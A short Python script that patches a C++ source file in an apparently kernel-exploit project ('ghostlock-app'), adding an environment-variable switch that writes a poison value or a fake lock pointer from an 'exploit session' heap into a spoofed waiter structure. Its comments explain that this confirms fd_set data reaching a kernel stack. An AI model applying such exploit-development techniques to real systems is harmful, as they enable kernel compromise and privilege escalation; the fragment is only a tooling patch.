p = r"ghostlock-app\src\core\route\select_stack_route.cpp"
s = open(p, encoding='utf-8', newline='').read()
nl = "\r\n" if "\r\n" in s else "\n"

# find the lock word entry and prepend a poison override
start = s.find("                {9, ")
assert start > 0, "lock word not found"
new = nl.join([
    "                /* GLK_POISON_LOCK poisons waiter->lock (0x38).  The chain",
    "                 * reads it unconditionally at [4] and trylocks it, so a fault",
    "                 * is a clean proof that the fd_set bits do reach the waiter's",
    "                 * kernel stack (the task word is only touched after a",
    "                 * successful dequeue, which RB_EMPTY_NODE() may skip). */",
    "                {9, std::getenv(\"GLK_POISON_LOCK\") != nullptr",
    "                          ? 0xdead0000dead0000ULL",
    "                          : (arm_child && std::getenv(\"GLK_LOCK_ZERO\") == nullptr)",
    "                                    ? static_cast<uint64_t>(",
    "                                              session::g_exploit_session.heap.current.fake_lock)",
    "                                    : (clean ? clean_lock_final",
    "                                             : (session::g_exploit_session.heap.current",
    "                                                        .fake_lock)),",
    "                 \"lock\"},",
])
end = s.find("\"lock\"},", start)
end = s.find(nl, end) + 1
s = s[:start] + new + s[end:]
open(p, 'w', encoding='utf-8', newline='').write(s)
print("GLK_POISON_LOCK added")
